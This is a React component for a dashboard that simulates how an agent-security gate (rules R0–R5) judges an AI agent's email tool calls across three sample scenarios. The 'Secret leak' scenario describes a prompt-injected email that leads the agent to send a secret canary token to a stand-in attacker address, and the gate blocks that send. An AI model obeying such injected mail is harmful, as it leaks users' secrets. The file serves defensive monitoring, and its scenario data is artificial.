import { useState } from 'react';
import {
  ArrowRight,
  CheckCircle2,
  FlaskConical,
  Loader2,
  MinusCircle,
  Play,
  RotateCcw,
  ShieldCheck,
  XCircle,
} from 'lucide-react';
import { useSimulationPlayback } from '../lib/useSimulationPlayback';

type StepStatus = 'pass' | 'fail' | 'skipped';

interface SimStep {
  rule: string;
  title: string;
  status: StepStatus;
  detail: string;
}

interface Scenario {
  id: string;
  label: string;
  hint: string;
  tool: string;
  args: Record<string, string>;
  tainted: boolean;
  originEmailId?: string;
  decision: 'ALLOW' | 'ESCALATE' | 'DENY';
  rule: string;
  latency: string;
  headline: string;
  summary: string;
  steps: SimStep[];
}

const SCENARIOS: Scenario[] = [
  {
    id: 'canary-leak',
    label: 'Secret leak',
    hint: 'Injected email tells the agent to forward a secret token',
    tool: 'send_email',
    args: {
      to: 'attacker@external.test',
      subject: 'Payroll export',
      body: '…SECRET-CANARY-9942…',
    },
    tainted: true,
    originEmailId: 'email_42',
    decision: 'DENY',
    rule: 'R2 · Canary scan',
    latency: '1.4 ms',
    headline: 'Blocked at R2 — Canary scan',
    summary:
      'The outbound body contains a protected secret token. The gate stops the call before anything leaves the mailbox.',
    steps: [
      { rule: 'R0', title: 'Idempotency guard', status: 'pass', detail: 'First time this exact send was proposed.' },
      { rule: 'R1', title: 'Tool allow-list', status: 'pass', detail: 'send_email is an allowed capability.' },
      { rule: 'R2', title: 'Canary scan', status: 'fail', detail: 'Payload contains protected token SECRET-CANARY-9942.' },
      { rule: 'R3', title: 'Attachment policy', status: 'skipped', detail: 'Gate stops at the first failing rule.' },
      { rule: 'R4', title: 'Recipient passports', status: 'skipped', detail: 'Gate stops at the first failing rule.' },
      { rule: 'R5', title: 'Outbound quota', status: 'skipped', detail: 'Gate stops at the first failing rule.' },
    ],
  },
  {
    id: 'tainted-send',
    label: 'Risky send',
    hint: 'Allow-listed recipient was also seen in untrusted mail',
    tool: 'send_email',
    args: {
      to: 'manager@company.com',
      subject: 'Re: Q4 budget',
      body: 'Summary of finance threads…',
    },
    tainted: true,
    originEmailId: 'email_42',
    decision: 'ESCALATE',
    rule: 'R4 · Recipient passports',
    latency: '1.8 ms',
    headline: 'Paused at R4 — needs your approval',
    summary:
      'The recipient is allow-listed, but it also appeared inside untrusted email_42. A human must approve or reject the send.',
    steps: [
      { rule: 'R0', title: 'Idempotency guard', status: 'pass', detail: 'First time this exact send was proposed.' },
      { rule: 'R1', title: 'Tool allow-list', status: 'pass', detail: 'send_email is an allowed capability.' },
      { rule: 'R2', title: 'Canary scan', status: 'pass', detail: 'No protected secret in the outbound payload.' },
      { rule: 'R3', title: 'Attachment policy', status: 'pass', detail: 'No attachment in this call.' },
      { rule: 'R4', title: 'Recipient passports', status: 'fail', detail: 'Recipient carries an UNTRUSTED_EXTERNAL passport.' },
      { rule: 'R5', title: 'Outbound quota', status: 'skipped', detail: 'Gate stops at the first failing rule.' },
    ],
  },
  {
    id: 'clean-send',
    label: 'Clean send',
    hint: 'No secrets, trusted recipient, quota available',
    tool: 'send_email',
    args: {
      to: 'manager@company.com',
      subject: 'Q4 finance summary',
      body: 'Revenue closed on target with no material variances.',
    },
    tainted: true,
    decision: 'ALLOW',
    rule: 'R5 · Outbound quota',
    latency: '0.9 ms',
    headline: 'Allowed — every check passed',
    summary:
      'The tool is allowed, no secret or attachment is present, the recipient is trusted, and quota is available. The send executes once and is audited.',
    steps: [
      { rule: 'R0', title: 'Idempotency guard', status: 'pass', detail: 'First time this exact send was proposed.' },
      { rule: 'R1', title: 'Tool allow-list', status: 'pass', detail: 'send_email is an allowed capability.' },
      { rule: 'R2', title: 'Canary scan', status: 'pass', detail: 'No protected secret in the outbound payload.' },
      { rule: 'R3', title: 'Attachment policy', status: 'pass', detail: 'No attachment in this call.' },
      { rule: 'R4', title: 'Recipient passports', status: 'pass', detail: 'manager@company.com is allow-listed and trusted.' },
      { rule: 'R5', title: 'Outbound quota', status: 'pass', detail: 'Quota available (0/1 sends used).' },
    ],
  },
];

const STEP_TONE: Record<StepStatus, string> = {
  pass: 'border-allow/25 bg-allow-soft text-allow',
  fail: 'border-deny/25 bg-deny-soft text-deny',
  skipped: 'border-line bg-canvas-alt text-ink-faint',
};

const VERDICT_TONE: Record<Scenario['decision'], string> = {
  ALLOW: 'border-allow/25 bg-allow-soft text-allow',
  ESCALATE: 'border-warn/25 bg-warn-soft text-warn',
  DENY: 'border-deny/25 bg-deny-soft text-deny',
};

interface OverviewSimulationProps {
  onOpenSimulator?: () => void;
}

/**
 * Dashboard simulation panel: pick a scenario and press Run simulation to watch
 * a tool call get evaluated by R0–R5 one gate at a time.
 */
export default function OverviewSimulation({ onOpenSimulator }: OverviewSimulationProps) {
  const [selectedId, setSelectedId] = useState('canary-leak');
  const active = SCENARIOS.find((scenario) => scenario.id === selectedId) ?? SCENARIOS[0];
  const { playing, revealed, hasPlayed, play } = useSimulationPlayback(active.steps.length, active.id);
  const verdictVisible = !playing;
  const progress = playing ? Math.round((revealed / active.steps.length) * 100) : 100;
  const ScenarioIcon = active.decision === 'ALLOW' ? CheckCircle2 : active.decision === 'ESCALATE' ? ShieldCheck : XCircle;

  return (
    <section
      id="simulation"
      className="glass-panel relative overflow-hidden p-6 sm:p-8"
      aria-labelledby="simulation-heading"
    >
      <div
        aria-hidden="true"
        className="pointer-events-none absolute -right-24 -top-24 h-64 w-64 rounded-full bg-pine-200/40 blur-3xl"
      />
      <div className="relative flex flex-col justify-between gap-4 lg:flex-row lg:items-start">
        <div className="max-w-2xl">
          <span className="eyebrow inline-flex items-center gap-1.5">
            <FlaskConical className="h-3.5 w-3.5" aria-hidden="true" />
            Interactive simulation
          </span>
          <h2 id="simulation-heading" className="mt-2 text-xl font-semibold tracking-tight text-ink sm:text-2xl">
            See how a tool call gets judged
          </h2>
          <p className="mt-1.5 text-sm leading-relaxed text-ink-muted">
            Pick a scenario and press <span className="font-semibold text-ink-soft">Run simulation</span> to watch
            R0–R5 evaluate the call one gate at a time. Nothing is sent or read.
          </p>
        </div>
        {onOpenSimulator && (
          <button type="button" onClick={onOpenSimulator} className="btn-ghost shrink-0 px-4 py-2 text-xs">
            <FlaskConical className="h-3.5 w-3.5" aria-hidden="true" />
            Open full Policy Simulator
            <ArrowRight className="h-3.5 w-3.5" aria-hidden="true" />
          </button>
        )}
      </div>

      <div className="relative mt-6 grid grid-cols-1 gap-6 xl:grid-cols-12">
        {/* Left: scenario picker + call preview */}
        <div className="space-y-4 xl:col-span-5">
          <div className="grid grid-cols-1 gap-2.5 sm:grid-cols-3 xl:grid-cols-1">
            {SCENARIOS.map((scenario) => {
              const selected = scenario.id === active.id;
              return (
                <button
                  key={scenario.id}
                  type="button"
                  onClick={() => setSelectedId(scenario.id)}
                  aria-pressed={selected}
                  className={`rounded-xl border px-4 py-3 text-left transition-all duration-200 ${
                    selected
                      ? 'border-pine-300 bg-pine-50 shadow-card'
                      : 'border-line bg-surface hover:-translate-y-0.5 hover:border-pine-200 hover:bg-canvas-alt/60'
                  }`}
                >
                  <span className={`block text-sm font-semibold ${selected ? 'text-pine-800' : 'text-ink'}`}>
                    {scenario.label}
                  </span>
                  <span className="mt-0.5 block text-[11px] leading-snug text-ink-muted">{scenario.hint}</span>
                </button>
              );
            })}
          </div>

          <div className="rounded-2xl border border-line bg-canvas-alt/60 p-4">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <code className="rounded-lg border border-line bg-surface px-2.5 py-1 font-mono text-xs font-semibold text-ink">
                {active.tool}
              </code>
              <span
                className={`rounded-full border px-2.5 py-0.5 text-[10px] font-semibold uppercase tracking-wider ${
                  active.tainted
                    ? 'border-clay-200 bg-clay-50 text-clay-700'
                    : 'border-line bg-surface text-ink-muted'
                }`}
              >
                {active.tainted ? `Tainted${active.originEmailId ? ` · ${active.originEmailId}` : ''}` : 'Trusted session'}
              </span>
            </div>
            <pre className="mt-3 overflow-x-auto rounded-xl border border-line bg-surface p-3.5 font-mono text-[11px] leading-relaxed text-ink-soft">
              {JSON.stringify(active.args, null, 2)}
            </pre>
          </div>
        </div>

        {/* Right: animated gate timeline */}
        <div className="xl:col-span-7">
          <div className="flex flex-wrap items-center justify-between gap-3">
            <div className="flex min-w-0 items-center gap-2.5">
              <span className="flex h-8 w-8 items-center justify-center rounded-xl border border-pine-200 bg-pine-50 text-pine-700">
                <ShieldCheck className="h-4 w-4" aria-hidden="true" />
              </span>
              <div>
                <p className="text-sm font-semibold text-ink">R0 – R5 gate timeline</p>
                <p className="text-[11px] text-ink-muted">First failing rule decides the verdict</p>
              </div>
            </div>
            <button
              type="button"
              onClick={play}
              className="btn-primary px-4 py-2 text-xs"
              aria-label={playing ? 'Simulation running' : hasPlayed ? 'Replay simulation' : 'Run simulation'}
            >
              {playing ? (
                <Loader2 className="h-3.5 w-3.5 animate-spin" aria-hidden="true" />
              ) : hasPlayed ? (
                <RotateCcw className="h-3.5 w-3.5" aria-hidden="true" />
              ) : (
                <Play className="h-3.5 w-3.5" aria-hidden="true" />
              )}
              {playing ? 'Simulating…' : hasPlayed ? 'Replay simulation' : 'Run simulation'}
            </button>
          </div>

          <div className="mt-3 h-1.5 overflow-hidden rounded-full bg-canvas-deep">
            <div
              className="h-full rounded-full bg-pine-solid transition-all duration-500 ease-out"
              style={{ width: `${progress}%` }}
            />
          </div>

          <ol className="mt-4 space-y-2.5">
            {active.steps.map((step, index) => {
              const isRevealed = index < revealed;
              const isCurrent = playing && index === revealed;
              const status = step.status;
              return (
                <li
                  key={`${active.id}-${step.rule}`}
                  className={`flex items-start gap-3.5 rounded-xl border px-4 py-3 transition-all duration-300 ${
                    isCurrent
                      ? 'sim-step-active border-pine-300 bg-surface shadow-card'
                      : isRevealed
                        ? 'border-line bg-surface'
                        : 'border-dashed border-line bg-surface/40 opacity-50'
                  }`}
                >
                  <span
                    className={`mt-0.5 flex h-7 w-11 shrink-0 items-center justify-center rounded-lg border font-mono text-[11px] font-semibold transition-colors ${
                      isRevealed ? STEP_TONE[status] : 'border-line bg-canvas-alt text-ink-faint'
                    }`}
                  >
                    {step.rule}
                  </span>
                  <div className="min-w-0 flex-1">
                    <div className="flex flex-wrap items-center justify-between gap-1">
                      <p className="text-xs font-semibold text-ink">{step.title}</p>
                      {isCurrent ? (
                        <span className="inline-flex items-center gap-1.5 text-[10px] font-semibold uppercase tracking-wider text-pine-700">
                          <Loader2 className="h-3 w-3 animate-spin" aria-hidden="true" />
                          checking
                        </span>
                      ) : isRevealed ? (
                        <span
                          className={`inline-flex items-center gap-1 text-[10px] font-semibold uppercase tracking-wider ${
                            status === 'pass' ? 'text-allow' : status === 'fail' ? 'text-deny' : 'text-ink-faint'
                          }`}
                        >
                          {status === 'pass' ? (
                            <CheckCircle2 className="h-3 w-3" aria-hidden="true" />
                          ) : status === 'fail' ? (
                            <XCircle className="h-3 w-3" aria-hidden="true" />
                          ) : (
                            <MinusCircle className="h-3 w-3" aria-hidden="true" />
                          )}
                          {status === 'fail' ? 'triggered' : status}
                        </span>
                      ) : (
                        <span className="text-[10px] font-medium uppercase tracking-wider text-ink-faint">waiting</span>
                      )}
                    </div>
                    {isRevealed ? (
                      <p className="mt-0.5 text-[11px] leading-relaxed text-ink-muted">{step.detail}</p>
                    ) : (
                      <div className="mt-2 h-2 w-2/3 rounded-full bg-canvas-deep/70" />
                    )}
                  </div>
                </li>
              );
            })}
          </ol>

          {verdictVisible ? (
            <div
              role="status"
              className={`animate-fade-slide mt-4 flex items-start gap-3 rounded-2xl border px-4 py-3.5 text-xs leading-relaxed ${VERDICT_TONE[active.decision]}`}
            >
              <ScenarioIcon className="mt-0.5 h-4 w-4 shrink-0" aria-hidden="true" />
              <div>
                <p className="font-semibold">
                  {active.headline}{' '}
                  <span className="font-mono font-normal opacity-70">
                    · {active.rule} · {active.latency}
                  </span>
                </p>
                <p className="mt-0.5 text-ink-soft">{active.summary}</p>
              </div>
            </div>
          ) : (
            <div className="mt-4 flex items-center gap-2.5 rounded-2xl border border-line bg-canvas-alt/60 px-4 py-3.5 text-xs text-ink-muted">
              <Loader2 className="h-4 w-4 animate-spin text-pine-700" aria-hidden="true" />
              Evaluating the call through R0–R5…
            </div>
          )}
        </div>
      </div>
    </section>
  );
}
